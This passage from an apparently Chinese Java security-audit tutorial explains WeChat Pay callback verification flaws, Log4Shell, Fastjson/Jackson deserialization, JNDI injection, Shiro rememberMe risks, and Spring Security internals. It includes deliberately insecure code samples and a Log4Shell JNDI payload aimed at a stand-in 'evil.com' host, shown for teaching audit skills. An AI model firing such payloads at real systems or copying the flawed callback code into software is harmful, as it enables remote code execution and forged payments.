签名 = f(时间 + 随机数 + 报文)

String message = timestamp + "\n" + nonce + "\n" + body + "\n";
```
拿到这个签名之后，我们要用用微信的公钥，验证这个 f(...) 是不是微信算出来的

以一个例子来说明常见的验签逻辑：
```java
public NotifyMeta verify(HttpServletRequest request, String body) {

    // 1. 取 header
    String signature = request.getHeader("Wechatpay-Signature");
    String timestamp = request.getHeader("Wechatpay-Timestamp");
    String nonce = request.getHeader("Wechatpay-Nonce");
    String serial = request.getHeader("Wechatpay-Serial");

    // 2. 基础校验
    assertNotEmpty(signature, timestamp, nonce, serial);

    // 3. 时间窗口校验(用于防重放，但有些时候这个防重放的功能是通过幂等做的)
    checkTimestamp(timestamp);

    // 4. 构造签名原文
    String message = timestamp + "\n" + nonce + "\n" + body + "\n";

    // 5. 获取微信公钥（通过 serial）
    PublicKey publicKey = certificateManager.getPublicKey(serial);

    // 6. RSA 验签
    boolean valid = rsaVerify(publicKey, message, signature);

    if (!valid) {
        throw new SecurityException("invalid signature");
    }

    return new NotifyMeta(serial, timestamp, nonce);
}
```
那么问题可能出在哪里呢？

**① 调用了验签，但是不关心验签结果**
```java
notifyVerifier.verify(request, body);
// true or fasle? no care——>继续往下走
paymentNotifyService.handleWechatPaySuccess(notifyData);
```
像这样只是捕获异常也是的
```java
try {
    notifyVerifier.verify(request, body);
} catch (Exception e) {
    log.warn("verify failed", e);
}

// 验签结果仅仅只影响了日志，但是没有影响业务逻辑——>继续处理
paymentNotifyService.handleWechatPaySuccess(notifyData);
```

**② 不校验时间戳**
```java
// 完全没有时间窗口校验
notifyVerifier.verify(request, body);
```
攻击者抓到一条真实回调——>几天后再次发送——>验签完全通过 ✅

**③ 忽略 serial，使用固定公钥**
```java
PublicKey publicKey = loadLocalPublicKey(); // 写死的

rsaVerify(publicKey, message, signature);
```
👉 微信平台证书是会轮换的，不更换会导致错误信任旧证书，以及新证书全部失败

**④ 只要“解密成功”就当作合法**
```java
WechatPayNotifyData notifyData = notifyDecryptor.decrypt(body);

// 认为已经安全
paymentNotifyService.handleWechatPaySuccess(notifyData);
```
这个还真有一个糟糕的例子
```java
    /**
     * 支付成功回调
     *
     * @param request
     */
    @RequestMapping("/paySuccess")
    public void paySuccessNotify(HttpServletRequest request, HttpServletResponse response) throws Exception {
        // 读取数据
        String body = readData(request);
        log.info("支付成功回调：{}", body);

        // 数据解密
        String plainText = decryptData(body);
        log.info("解密后的文本：{}", plainText);

        JSONObject jsonObject = JSON.parseObject(plainText);
        String outTradeNo = jsonObject.getString("out_trade_no");// 商户平台订单号
        String transactionId = jsonObject.getString("transaction_id");// 微信支付交易号

        log.info("商户平台订单号：{}", outTradeNo);
        log.info("微信支付交易号：{}", transactionId);

        // 业务处理，修改订单状态、来单提醒
        orderService.paySuccess(outTradeNo);

        // 给微信响应
        responseToWeixin(response);
    }

```
❓发生了什么？

整个流程只做了一件事：

👉 解密成功 → 直接当作合法订单处理

也就是说：
- ❌ 没有验签（不知道是不是微信发的）
- ❌ 没有校验数据是否被篡改
- ❌ 没有任何来源可信判断

实际效果就是： 任何人只要构造一份“能被解密”的数据，就可以触发你的业务逻辑

当然这并不是最大的问题，在这个例子里面，甚至订单被记录为合法这个操作是在解密之前。开发者从设计上就没有“验签”这个概念

另外，题外话，这个代码的另一个问题是，把完整支付报文（甚至是解密后的敏感信息）直接打到日志，其实是不合适的。
```java
log.info("支付成功回调：{}", body);
log.info("解密后的文本：{}", plainText);
```
这在生产环境中通常是不合适的，可能带来：
- 敏感数据泄露（订单信息、用户信息）
- 合规风险（尤其是金融/支付场景）

PS:很不幸运的是，这个项目的设计之中，还有不太恰当的权限管理，进一步放大了这个不起眼的问题，形成了完整的数据泄露攻击链。


### 3.7 一些典型的，值得一提的方向

#### 3.7.1 log4j

谈到 Log4j 漏洞（Log4Shell），一个很容易被误解但**非常关键的点**是：

❗*漏洞存在于 **log4j-core** 中，而不是 log4j-api*

**第一步：看依赖里有没有 `log4j-core` ，在 Maven 项目中，先看依赖树：**
```bash
mvn dependency:tree -Dincludes=log4j
````
重点关注：是否存在 `log4j-core`，以及版本是多少。另外不只是关注开发者自己引入的依赖，还要关注通过依赖链引入的。

版本判断（是否存在漏洞）

| 版本                | 风险       |
| ----------------- | -------- |
| `< 2.15.0`        | 高危（Log4Shell） |
| `2.15.0 ~ 2.16.0` | 仍有问题     |
| `>= 2.17.0`       | 安全       |

👉 因此：只有在 **存在 log4j-core 且版本较低时，风险才真正存在**

✳️ **几个容易误判的地方**
- 只有 log4j-api，不算使用 log4j ，没有漏洞
```text
log4j-api:2.x.x
```
- 出现 log4j-to-slf4j，只是桥接（把 log4j 日志转发到其他框架，比如 logback），也不算真正使用 log4j
```text
log4j-to-slf4j
```

🚩 **如果存在漏洞版本**

当发现，例如：
```text
log4j-core:2.14.1
```
这时候才需要进一步分析漏洞是否会被利用

并不是有漏洞就一定能打（当然即便不能够打，也值得升级依赖，否则后续更新功能依旧可能引入能够打地漏洞），关键看：

> 用户输入是否进入 logger，并且未经过安全处理

🔍 **重点关注点**：用户输入来源是否直接拼接到日志中，例如

* HTTP 请求参数（query / body）
* Header（User-Agent / X-Forwarded-For 等）
* 表单输入
* 文件内容
* 数据库字段（⚠️ 很容易忽略，可能用户输入，先通过HTTP请求参数进入数据库，在后续的查询之中有作为输入进入logger）

危险写法例如：

```java
logger.info("user input: " + userInput);
```
或：
```java
logger.error("error: {}", userInput);
```
👉 如果 `userInput` 可控，就有风险

典型 payload：

```text
${jndi:ldap://xxx.com/a}
```
如果能进入日志系统并被解析，就可能触发远程加载

一个更具体一点的例子
```java
@GetMapping("/test")
public String test(String name) {
    logger.info("user: " + name);
    return "ok";
}
```
如果访问：
```text
/test?name=${jndi:ldap://evil.com/a}
```
在存在漏洞版本的 log4j-core 下，就可能被利用


#### 3.7.2 反序列化

**第一步：分析“反序列化入口”**

核心思想是：
> ❗ 所有“把字符串 / 字节 → 对象”的地方都要看

🔍 Fastjson 相关入口

✔ 常见方法有
```java
JSON.parseObject(json)
JSON.parseObject(json, Object.class)
JSON.parse(json)
JSON.parseArray(json)
```
一些比较危险的写法比如

❗ ① 通用解析（高风险）：类型不固定，可能触发 autoType / 绕过
```java
Object obj = JSON.parseObject(json, Object.class);
Object obj = JSON.parse(json);
```
⚠️ ② 不明确类型：
```java
JSONArray arr = JSON.parseArray(json);
```
🔎 Jackson 入口

```java
objectMapper.readValue(json, Xxx.class)
```
一些比较危险的写法比如

❗ ① 通用类型
```java
objectMapper.readValue(json, Object.class);
```
❗ ② 多态类型
```java
objectMapper.enableDefaultTyping()
```
开启后：
```java
readValue(json, BaseClass.class)
```
❗ 可能被利用

🔍 原生 Java（高危）入口
```java
ObjectInputStream.readObject()
```
✔ 最经典反序列化漏洞入口

✔ 直接高危


🔍 工具类封装
```java
JsonUtil.parse(json)
```
内部可能写的不安全：
```java
return JSON.parseObject(json);
```
因此必须全局搜索调用链

🔍 JSONReader
```java
JSONReader reader = new JSONReader(...);
reader.readObject();
```
🔍 其他框架还有：
* Hessian
* XStream
* Kryo


**第二步：看“数据来源”**

> 漏洞成立的前提 = 数据可控

一些常见来源：

| 来源              | 风险 |
| --------------- | - |
| HTTP 参数 / Body  |  高 |
| Header / Cookie |  高 |
| WebSocket       |  高 |
| 文件上传            | 高 |
| 数据库 / Redis     | 中 |
| 第三方接口           |  中 |
| 内部常量            | 低 |

📌 一些危险的示例

```java
String json = request.getParameter("data");
JSON.parseObject(json, Object.class);
```

```java
String json = httpClient.doGet(url);
JSON.parseObject(json);
```

如果数据来源于外部，则需要判断是否可控

**第三步：看“解析方式”**

✔ 安全写法：明确类型，不触发 autoType
```java
User user = JSON.parseObject(json, User.class);
```

× 危险写法：通用反序列化

```java
Object obj = JSON.parseObject(json, Object.class);
```

**第四步：看配置（Fastjson / Jackson）**

⚠️ **Fastjson**高危配置：
```java
ParserConfig.getGlobalInstance().setAutoTypeSupport(true);
```
```java
JSON.parseObject(json, Object.class, Feature.SupportAutoType);
```
宽松白名单
```java
ParserConfig.getGlobalInstance().addAccept("com.xxx.");
```

⚠️ **Jackson**高危配置：
```java
objectMapper.enableDefaultTyping();
```
或：
```java
objectMapper.activateDefaultTyping(...)
```
**第五步：关注依赖版本**

📌 Fastjson

| 版本       | 风险   |
| -------- | ---- |
| < 1.2.83 | 存在绕过 |
| ≥ 1.2.83 | ✔ 安全 |

📌 Jackson

* 关注 databind 历史漏洞
* 重点不是版本，而是配置（DefaultTyping）


**第六步：看是否存在 Gadget（利用链）**

常见依赖有：
* commons-collections
* commons-beanutils
* groovy
* spring-core
* JdbcRowSetImpl（JDK）

#### 3.7.3 JNDI 

审计JNDI，首先需要理解JNDI是什么。

通俗而言是： 应用给出一个“名字” ，JNDI 帮它去某个命名/目录服务里把对应资源找出来 ，这些资源可能是数据源、EJB、LDAP 条目、RMI 对象引用之类

>PS: 3.7.1 中提到的 Log4j 漏洞，本质上并不是 “Log4j 本身就是 JNDI”，而是 Log4j 的某些 lookup 机制可触发 JNDI 解析，从而导致攻击面。


在企业 Java 里，它经常出现在这些场景：
- DataSource 查找
- LDAP 目录查询和认证
- 应用服务器资源注入
- 通过 RMI / LDAP / CORBA 等命名服务取对象

于是，当不可信输入能够影响 JNDI 的查找名、协议、目标地址或返回对象处理方式时，就可能把普通查询变成危险行为。

像SQLi，反序列漏洞，以及包括JNDI等注入问题的本质就在于：不可信数据进入解释器或敏感处理流程。

从审计角度看，这类问题的核心仍然是：不可信输入是否进入了敏感处理流程。因此重点关注两部分：
- ⭐用户可控输入
- ⭐命名解析、目录查询、对象获取等危险入口。

那么危险的入口有哪些呢？例如：

```java
InitialContext
Context
DirContext
InitialDirContext
lookup(
search(
bind(
rebind(
createSubcontext(
getAttributes(
```
其中最为值得关注的地方比如
```java
new InitialContext(...)
new InitialDirContext(...)
ctx.lookup(...)
dirContext.search(...)
```

在问题代码之中可能出现的形式比如
```java
String jndiName = prefix + userInput;
ctx.lookup(jndiName);
```
再比如
```java
Hashtable env = new Hashtable();
env.put(Context.PROVIDER_URL, url);
new InitialDirContext(env);
```
```java
DirContext ctx = new InitialDirContext(env);
ctx.search(baseDn, filter, controls);
```
```java
DataSource ds = (DataSource) ctx.lookup(jndiName);
```

那么在刚开始学习审计的时候，其实这对于我们来说，了解所有的风险函数是相当困难的。
但从这个漏洞的原理来看，一种更为舒适的动手方法是：关注那些不可信的输入来源，分析这些来源在后续是否进入到了某个敏感处理或执行流程之中。

如果不知道这个后续敏不敏感怎么办？我考虑分为两种情况：
- 调用了某个你不清楚的函数，这个时候很简单，你可以很方便地使用AI查询这个函数在干什么
- 使用了某个自己封装的工具类，这个时候，你需要进入调用链，分析底层究竟干了什么，调用了什么函数，遇到不知道的库函数依据上一条来处理


#### 3.7.4 Shiro反序列化


首先需要在依赖树之中关注shiro的版本，如果<=1.2.4，且项目之中还在使用rememberMe的话。那就很糟糕了。
在这些版本下，AES加密时采用的key是硬编码在代码中的（公开常量），这意味着攻击者非常容易伪造rememberMe进行攻击。

建议优先升级至官方已修复安全问题的最新稳定版本（如 1.12+ 或 2.x），并结合安全配置。

当然，shiro版本在1.2.4以上，不意味着是没有问题的。需要结合正确的cipherKey配置（显式设置强随机 cipherKey + 必要时关闭 RememberMe），才是安全的。

例如版本较新，但是cipherKey仍为默认或弱密钥，依旧不那么安全。

攻击者可以构造恶意序列化对象，并使用已知/猜测的 cipherKey 加密后写入 rememberMe Cookie，从而触发反序列化执行任意代码。


具体的，我们以一个shiro配置类为例进行分析

```java
@Configuration
public class ShiroConfig {

    @Bean
    public ShiroFilterFactoryBean shiroFilterFactoryBean(SecurityManager securityManager) {
        ShiroFilterFactoryBean shiroFilterFactoryBean = new ShiroFilterFactoryBean();
        shiroFilterFactoryBean.setSecurityManager(securityManager);

        shiroFilterFactoryBean.setLoginUrl("/login");
        shiroFilterFactoryBean.setUnauthorizedUrl("/unauthorized");

        Map<String, String> filterChainDefinitionMap = new LinkedHashMap<>();
        filterChainDefinitionMap.put("/login", "anon");
        filterChainDefinitionMap.put("/logout", "anon");
        filterChainDefinitionMap.put("/static/**", "anon");
        // 正确做法：使用 "authc" 要求必须登录（推荐移除 RememberMe 后使用）
        filterChainDefinitionMap.put("/**", "authc");

        shiroFilterFactoryBean.setFilterChainDefinitionMap(filterChainDefinitionMap);
        return shiroFilterFactoryBean;
    }

    @Bean
    public SecurityManager securityManager() {
        DefaultWebSecurityManager securityManager = new DefaultWebSecurityManager();
        securityManager.setRealm(myRealm());

        // ✅ 正确做法：如果业务不需要记住我功能，直接移除 RememberMeManager

        // ❌ 错误/风险配置：
        // securityManager.setRememberMeManager(rememberMeManager());  // 容易忘记配置密钥

        return securityManager;
    }

    @Bean
    public MyRealm myRealm() {
        return new MyRealm();
    }

    /**
     *  正确的 RememberMe 配置（如果业务确实需要）
     * 必须显式设置强随机 cipherKey
     */
    // @Bean   // ← 如果不需要 RememberMe，请直接删除整个方法
    public CookieRememberMeManager rememberMeManager() {
        CookieRememberMeManager cookieRememberMeManager = new CookieRememberMeManager();

        // ✅ 正确：使用强随机密钥（生产环境必须这样做）
        // 推荐方式：每次部署时通过 SecureRandom 生成新密钥，并配置到配置文件中
        //把 cipherKey 放到 application.yml 中，通过 @Value 注入，避免硬编码在 Java 类里。
        byte[] cipherKey = Base64.getDecoder().decode("你的强随机Base64密钥至少32字节推荐");
        cookieRememberMeManager.setCipherKey(cipherKey);

        // ✅ 推荐：自定义 Cookie 名称，降低指纹识别风险
        SimpleCookie cookie = new SimpleCookie("REMEMBER_ME");
        cookie.setHttpOnly(true);
        cookie.setMaxAge(86400 * 7);   // 7天，根据业务调整
        cookieRememberMeManager.setCookie(cookie);

        return cookieRememberMeManager;
    }

    // AOP 支持
    @Bean
    public DefaultAdvisorAutoProxyCreator defaultAdvisorAutoProxyCreator() {
        DefaultAdvisorAutoProxyCreator creator = new DefaultAdvisorAutoProxyCreator();
        creator.setProxyTargetClass(true);
        return creator;
    }

    @Bean
    public AuthorizationAttributeSourceAdvisor authorizationAttributeSourceAdvisor(SecurityManager securityManager) {
        AuthorizationAttributeSourceAdvisor advisor = new AuthorizationAttributeSourceAdvisor();
        advisor.setSecurityManager(securityManager);
        return advisor;
    }
}
```
补充：在不使用 RememberMe 的情况下，建议还是全局搜索一下 `RememberMe` 相关配置（包括 RememberMeManager、setRememberMe、CookieRememberMeManager 等），以避免出现开发者主观上不打算使用，但实际上在配置或代码路径中仍然启用了 RememberMe 的情况。

另一点值得补充的是，并不是存在 Shiro 反序列化风险点，就一定能够形成可以利用的完整攻击链。

可以用一个比较直观的类比来理解：

假设一个没有拿斧头的攻击者，目标是闯入房子里，用斧头把桌子砸坏。  
Shiro 的反序列化问题，本质上相当于**给攻击者打开了一扇门**，但攻击能否真正发生，还取决于另一个关键条件：

👉 **屋子里有没有“斧头”可以用。**

这里的“斧头”，就是反序列化利用所依赖的 **gadget 链**（例如 commons-collections 等）。

更准确地说：
- Shiro RememberMe 提供的是一个**可控反序列化入口**
- 是否能进一步利用（例如 RCE）
- 取决于 classpath 中是否存在**可利用的 gadget**

但值得注意的是：
> ❗ 即便当前环境中不存在可用的 gadget 链，这个问题依然不应该被忽略。

原因在于：
- 项目依赖是动态变化的
- 后续开发中**很可能引入新的第三方库**
- 一旦引入可利用 gadget，这个原本“不可利用”的风险点就会**立即转变为可利用漏洞**


因此，更合理的处理方式是：

👉 将其视为一个**潜在高风险入口点**，在审计或整改阶段就进行修复，而不是等到可利用条件齐备。


### 3.8 怎么看Spring Security部分的代码？

当然，我得说spring security看起来有些时候晕晕的，它对于很多安全机制都存在一些内置好的行为。

这会导致，有些时候，你以为它没有做，其实它做了。另一些时候，你以为它做了，实际上后面的逻辑被覆盖了的不幸情况。

因此我们还是需要比较深入地去学习一下。

Spring Security 5.7 之后推荐使用基于 Bean 的 Lambda 写法（Fluent API 链式写法），这种写法可读性更强且更易扩展，虽然不习惯流式写法的人可能一开始会有些困惑。一个简单的例子如下：

```java
@Configuration
@EnableWebSecurity
public class SecurityConfig {

    @Bean
    public SecurityFilterChain securityFilterChain(HttpSecurity http) throws Exception {
        http
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/public/**").permitAll()  // 公开接口
                .anyRequest().authenticated()              // 其他请求需要登录
            )
            .formLogin(withDefaults())                       // 使用默认表单登录
            .httpBasic(withDefaults());                      // 支持 HTTP Basic
        return http.build();
    }

    @Bean
    public PasswordEncoder passwordEncoder() {
    return new BCryptPasswordEncoder();
    }
}
```
在这个写法里面
1. `http.authorizeHttpRequests(auth -> auth ... )`这里通过 Lambda 接口配置授权规则。
2. `requestMatchers("/public/**").permitAll()`匹配 /public/** 路径，允许所有访问。
3. `anyRequest().authenticated()`其他请求必须登录。
4. `formLogin(withDefaults())`和`httpBasic(withDefaults())`启用默认的登录方式（表单和 HTTP Basic）。

>`HttpSecurity`对象是整个安全配置的入口，每个配置方法都会返回同一个链对象，使得安全规则按顺序生效。

另外为了认证，还需要提供用户信息和密码编码
```java
@Service
public class MyUserDetailsService implements UserDetailsService {

    @Override
    public UserDetails loadUserByUsername(String username) throws UsernameNotFoundException {
        // 这里可以读取数据库、配置文件、Redis、API等
        Optional<UserEntity> user = userRepository.findByUsername(username);
        if(user.isEmpty()) throw new UsernameNotFoundException(username);

        return User.builder()
                   .username(user.get().getUsername())
                   .password(user.get().getPassword())
                   .roles(user.get().getRoles().toArray(new String[0]))
                   .build();
    }
}
```
这个东西是干什么的？看起来好像是在某个数据资源里面查用户信息，那……我需要在哪里调用它呢？


实际上，spring security在为我们做认证的时候，大概逻辑是这样的
```java
用户输入用户名+密码
     ↓
UserDetailsService.loadUserByUsername
     ↓
PasswordEncoder.matches
     ↓
登录成功 / 登录失败
```

即：UserDetailsService 用于根据用户名加载用户信息，Spring Security 会在登录认证时自动调用它，因此开发者不需要手动调用，只需提供 Bean 即可。

那么，其实像`PasswordEncoder()`也是如此被调用的。它在这个地方启动了一个密码比对的作用。需要注意的一点是，`PasswordEncoder()`默认使用的是Bcrypt，如果为了适配老系统，或者其他的哈希，这个时候你可能就要重写一个`PawwordEncoder()`了，比如这个样子。新项目一般不建议这样。
```java
public class MyPasswordEncoder implements PasswordEncoder {
    @Override
    public String encode(CharSequence rawPassword) {
        // 你自己的加密逻辑
    }

    @Override
    public boolean matches(CharSequence rawPassword, String encodedPassword) {
        // 你自己的比对逻辑
    }
}
```
这个地方的原理就是，Spring的你把某个接口的实现注册成Bean，它在需要的时候自动注入使用。也就是说，只要容器里有你这个 UserDetailsService Bean，Spring Security 的认证组件就会拿来用。
比如我来看spring security（6.0）源码里面是这样的，在DaoAuthenticationProvide类下大概流程是：
1. 根据用户名查用户。这里有一个有趣的东西是`prepareTimingAttackProtection();`，这个是用来防时序攻击的，即准备一个假的已编码的密码。后面哪怕没有这个用户，也会做一次密码校验。避免攻击者通过结果返回时间试探这个账号是否存在。
```java
	@Override
	protected final UserDetails retrieveUser(String username, UsernamePasswordAuthenticationToken authentication)
			throws AuthenticationException {
		prepareTimingAttackProtection();
		try {
			UserDetails loadedUser = this.getUserDetailsService().loadUserByUsername(username);
			if (loadedUser == null) {
				throw new InternalAuthenticationServiceException(
						"UserDetailsService returned null, which is an interface contract violation");
			}
			return loadedUser;
		}
		catch (UsernameNotFoundException ex) {
			mitigateAgainstTimingAttack(authentication);
			throw ex;
		}
		catch (InternalAuthenticationServiceException ex) {
			throw ex;
		}
		catch (Exception ex) {
			throw new InternalAuthenticationServiceException(ex.getMessage(), ex);
		}
	}
```
2. 对“用户输入的密码”和“数据库中的密码”做校验，先判断有没有密码，然后取出前端传来的密码`String presentedPassword = authentication.getCredentials().toString();`，这个地方的`presentedPassword`就是用户这次登录输入的明文密码，最后通过`passwordEncoder.get().matches()`进行匹配
```java
	@Override
	protected void additionalAuthenticationChecks(UserDetails userDetails,
			UsernamePasswordAuthenticationToken authentication) throws AuthenticationException {
		if (authentication.getCredentials() == null) {
			this.logger.debug("Failed to authenticate since no credentials provided");
			throw new BadCredentialsException(this.messages
				.getMessage("AbstractUserDetailsAuthenticationProvider.badCredentials", "Bad credentials"));
		}
		String presentedPassword = authentication.getCredentials().toString();
		if (!this.passwordEncoder.get().matches(presentedPassword, userDetails.getPassword())) {
			this.logger.debug("Failed to authenticate since password does not match stored value");
			throw new BadCredentialsException(this.messages
				.getMessage("AbstractUserDetailsAuthenticationProvider.badCredentials", "Bad credentials"));
		}
	}
```
3. 认证成功后，构造最终登录成功的 Authentication 对象。但它多做了一件事：检查是否需要升级密码编码，然后再去调用父类逻辑`return super.createSuccessAuthentication(principal, authentication, user);`
```java
	@Override
	protected Authentication createSuccessAuthentication(Object principal, Authentication authentication,
			UserDetails user) {
		Assert.notNull(authentication.getCredentials(), "Authentication.getCredentials() cannot be null");
		String presentedPassword = authentication.getCredentials().toString();
		boolean isPasswordCompromised = this.compromisedPasswordChecker != null
				&& this.compromisedPasswordChecker.check(presentedPassword).isCompromised();
		if (isPasswordCompromised) {
			throw new CompromisedPasswordException("The provided password is compromised, please change your password");
		}
		String existingEncodedPassword = user.getPassword();
		boolean upgradeEncoding = existingEncodedPassword != null
				&& !Objects.equals(this.userDetailsPasswordService, UserDetailsPasswordService.NOOP)
				&& this.passwordEncoder.get().upgradeEncoding(existingEncodedPassword);
		if (upgradeEncoding) {
			String newPassword = this.passwordEncoder.get().encode(presentedPassword);
			user = this.userDetailsPasswordService.updatePassword(user, newPassword);
		}
		return super.createSuccessAuthentication(principal, authentication, user);
	}
```
可以基于这个去理解，其实很多步骤spring security已经帮我们做了



>题外话是，我们经常会建议使用更高级的密码哈希算法，比如 Bcrypt。这里也顺便说明一下 Bcrypt 的原理：它会自动生成随机盐（salt），并把盐一起编码进最终结果中。后续验证密码时，再从结果中读取盐并重新计算哈希。因此，Bcrypt 是专门为密码存储设计的算法。
>所以一个容易忽略的点是：当我们说“改用 Bcrypt”时，通常不需要再额外实现“加盐”步骤，因为 Bcrypt 本身已经自动完成了。
>不过 Bcrypt 并不会自动处理“胡椒（pepper）”。如果系统需要 pepper，一般还是需要开发者自行实现，并且要注意 pepper 的保密，通常不会和数据库放在一起。
>类似地，Argon2 和 Scrypt 也都具有自动加盐机制。
>另外值得一提的是，Bcrypt、Argon2 和 Scrypt 都属于“慢速哈希（slow hashing）”。但这里的“慢”和我们平时理解的“性能差”不太一样。
>比如 RSA 的慢，往往是因为计算本身复杂，我们通常希望它更快；而密码哈希算法的慢，则是有意设计出来的，用来提高暴力破解和字典攻击的成本。
>其中 Argon2 和 Scrypt 更进一步，它们不仅故意增加计算时间，还会在计算过程中占用大量内存（memory-hard），从而降低 GPU 或 ASIC 大规模并行破解的效率。
>不过这也意味着，在选择密码哈希算法时，需要在安全性与资源消耗之间做平衡。
>如果项目安全要求较高，并且希望抵抗 GPU 并行破解，那么 Argon2 通常是更现代的选择；而如果项目资源有限、兼容性要求高，或者认证请求量较大，那么 Bcrypt 往往会是更实际的方案。

在这个样例之后，我们再来看，spring security的核心架构

```code
HTTP Request
     │
FilterChainProxy
     │
SecurityFilterChain ──> AuthenticationFilter → AuthorizationFilter → ExceptionTranslationFilter → …
```
其中：
- FilterChainProxy：拦截所有 HTTP 请求，按顺序执行多个 SecurityFilter。
- SecurityFilterChain：每条链负责匹配特定请求路径，执行认证和授权逻辑。
- AuthenticationManager & AuthenticationProvider：管理和验证用户身份。
- AuthorizationManager / 授权策略：决定用户是否有权访问特定资源。
- UserDetailsService / ReactiveUserDetailsService：提供用户数据和角色信息。
- PasswordEncoder：密码加密和验证工具。


接下来我们从一些更加复杂的场景里学习spring security的配置，这个地方只是展示，配置是怎样的，帮助我们理解这个部分的逻辑。不会展示很多问题代码和要关注的审计点。

#### spring security的配置样例

**情景一：使用表单登录**
```java
@Configuration
@EnableWebSecurity
@EnableGlobalMethodSecurity(prePostEnabled = true) // 开启方法级权限
public class SecurityConfig {

    @Value("${app.security.remember-me-key}")
    private String rememberMeKey;

    @Value("${app.security.allowed-origins}")
    private String allowedOrigins;

    @Bean
    public PasswordEncoder passwordEncoder() {
        return new BCryptPasswordEncoder();
    }

    /**
     * 从数据库加载用户 (示例接口，此处仅给出签名)
     */
    @Bean
    public UserDetailsService userDetailsService(UserRepository userRepository) {
        return username -> userRepository.findByUsername(username)
            .map(user -> org.springframework.security.core.userdetails.User.builder()
                .username(user.getUsername())
                .password(user.getPassword())
                .roles(user.getRoles().stream()
                    .map(Role::getName)
                    .toArray(String[]::new))
                .accountLocked(user.isLocked())
                .disabled(!user.isEnabled())
                .build())
            .orElseThrow(() -> new UsernameNotFoundException("User not found: " + username));
    }

    @Bean
    public SecurityFilterChain filterChain(HttpSecurity http) throws Exception {
        http
            // ===== 强制 HTTPS =====
            .requiresChannel(channel -> channel
                .anyRequest().requiresSecure()
            )

            // ===== 安全响应头 =====
            .headers(headers -> headers
                .xssProtection(xss -> xss
                    .block(true))                         // X-XSS-Protection
                .contentSecurityPolicy(csp -> csp
                    .policyDirectives("script-src 'self'")) // CSP 基本策略
                .frameOptions(frame -> frame
                    .deny())                               // X-Frame-Options: DENY
                .httpStrictTransportSecurity(hsts -> hsts  // HSTS
                    .includeSubDomains(true)
                    .maxAgeInSeconds(31536000))
                .contentTypeOptions()                      // X-Content-Type-Options: nosniff
                .referrerPolicy(referrer -> referrer
                    .policy(ReferrerPolicy.SAME_ORIGIN))   // Referrer-Policy
            )

            // ===== CORS（前后端分离时必须） =====
            .cors(cors -> cors.configurationSource(corsConfigurationSource()))

            // ===== CSRF 双向保护 =====
            .csrf(csrf -> csrf
                .csrfTokenRepository(CookieCsrfTokenRepository.withHttpOnlyFalse()) // JS 可读
                .csrfTokenRequestHandler(new CsrfTokenRequestAttributeHandler())     // 默认从请求头读取
                .ignoringRequestMatchers("/api/public/**") // 公开 API 可忽略
            )

            // ===== 授权规则 =====
            .authorizeHttpRequests(auth -> auth
                .requestMatchers("/", "/home", "/login", "/error",
                                 "/css/**", "/js/**", "/images/**",
                                 "/api/public/**").permitAll()
                .requestMatchers("/admin/**").hasRole("ADMIN")
                .requestMatchers("/user/**").hasAnyRole("USER", "ADMIN")
                .anyRequest().authenticated()
            )

            // ===== 表单登录增强 =====
            .formLogin(form -> form
                .loginPage("/login")
                .loginProcessingUrl("/do-login")
                .successHandler(authenticationSuccessHandler())   // 自定义成功处理
                .failureHandler(authenticationFailureHandler())   // 自定义失败处理
                .permitAll()
            )

            // ===== 记住我（密钥外部化） =====
            .rememberMe(remember -> remember
                .key(rememberMeKey)
                .tokenValiditySeconds(7 * 24 * 60 * 60)
                .rememberMeParameter("remember-me")
                .userDetailsService(userDetailsService(null))  // 需注入真实 Bean
                .authenticationSuccessHandler(rememberMeSuccessHandler())
            )

            // ===== 退出登录 =====
            .logout(logout -> logout
                .logoutUrl("/do-logout")
                .logoutSuccessHandler(logoutSuccessHandler())  // 自定义成功处理
                .invalidateHttpSession(true)
                .clearAuthentication(true)
                .deleteCookies("JSESSIONID", "XSRF-TOKEN", "remember-me")
            )

            // ===== 异常处理 =====
            .exceptionHandling(ex -> ex
                .authenticationEntryPoint(authenticationEntryPoint())   // 未登录
                .accessDeniedHandler(accessDeniedHandler())             // 权限不足
            )

            // ===== 会话管理（Redis 持久化） =====
            .sessionManagement(session -> session
                .sessionCreationPolicy(SessionCreationPolicy.IF_REQUIRED)
                .maximumSessions(1)
                .maxSessionsPreventsLogin(false)
                .expiredUrl("/login?expired=true")
                .sessionRegistry(sessionRegistry())
            );

        return http.build();
    }

    // ========== 以下为辅助 Bean ==========

    @Bean
    public SessionRegistry sessionRegistry() {
        return new SessionRegistryImpl();
    }

    @Bean
    public HttpSessionEventPublisher httpSessionEventPublisher() {
        return new HttpSessionEventPublisher();
    }

    private CorsConfigurationSource corsConfigurationSource() {
        CorsConfiguration config = new CorsConfiguration();
        config.setAllowedOrigins(List.of(allowedOrigins));  // 不要用 "*"
        config.setAllowedMethods(Arrays.asList("GET", "POST", "PUT", "DELETE", "OPTIONS"));
        config.setAllowedHeaders(List.of("*"));
        config.setAllowCredentials(true); // 允许 Cookie
        config.setMaxAge(3600L);

        UrlBasedCorsConfigurationSource source = new UrlBasedCorsConfigurationSource();
        source.registerCorsConfiguration("/**", config);
        return source;
    }

    // ========== 自定义成功/失败处理器（审计日志 + 响应） ==========

    private AuthenticationSuccessHandler authenticationSuccessHandler() {
        return (request, response, authentication) -> {
            // 1. 记录审计日志
            log.info("User [{}] logged in from IP {}",
                     authentication.getName(), request.getRemoteAddr());
            // 2. 重置失败计数（假设有 Redis 计数器）
            // 3. 判断请求类型，决定响应
            if (isAjaxRequest(request)) {
                response.setContentType("application/json;charset=UTF-8");
                response.getWriter().write("{\"code\":200,\"message\":\"Login success\"}");
            } else {
                new SavedRequestAwareAuthenticationSuccessHandler()
                    .onAuthenticationSuccess(request, response, authentication);
            }
        };
    }

    private AuthenticationFailureHandler authenticationFailureHandler() {
        return (request, response, exception) -> {
            // 1. 记录失败日志
            log.warn("Login failed: {}", exception.getMessage());
            // 2. 增加失败计数，若超过阈值则锁定账户（在 UserDetailsService 中检查 locked）
            // 3. 返回友好错误
            if (isAjaxRequest(request)) {
                response.setStatus(401);
                response.setContentType("application/json;charset=UTF-8");
                response.getWriter().write("{\"code\":401,\"message\":\"Bad credentials\"}");
            } else {
                response.sendRedirect("/login?error=" + exception.getClass().getSimpleName());
            }
        };
    }

    private AuthenticationEntryPoint authenticationEntryPoint() {
        return (request, response, authException) -> {
            if (isAjaxRequest(request)) {
                response.setStatus(401);
                response.setContentType("application/json;charset=UTF-8");
                response.getWriter().write("{\"code\":401,\"message\":\"Unauthorized\"}");
            } else {
                response.sendRedirect("/login");
            }
        };
    }

    private AccessDeniedHandler accessDeniedHandler() {
